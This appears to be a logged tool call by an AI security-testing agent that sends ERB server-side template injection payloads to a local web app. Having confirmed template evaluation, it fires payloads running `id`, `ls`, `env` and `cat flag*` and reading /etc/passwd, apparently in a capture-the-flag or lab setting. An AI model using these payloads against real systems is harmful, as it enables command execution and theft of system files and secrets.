# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"ERB 已确认可执行（\u003c%= 7*7 %\u003e→49），测试命令执行与文件读取能力","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"number":"1","sentence":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","timeout":10,"url":"http://127.0.0.1:4567/generate","variables":{"p":["\u003c%= `id` %\u003e","\u003c%= File.read('/etc/passwd') %\u003e","\u003c%= Dir.pwd %\u003e","\u003c%= `ls` %\u003e","\u003c%= `env` %\u003e","\u003c%= `cat flag*` %\u003e"]}},"identifier":"erb_rce_probe"}
```

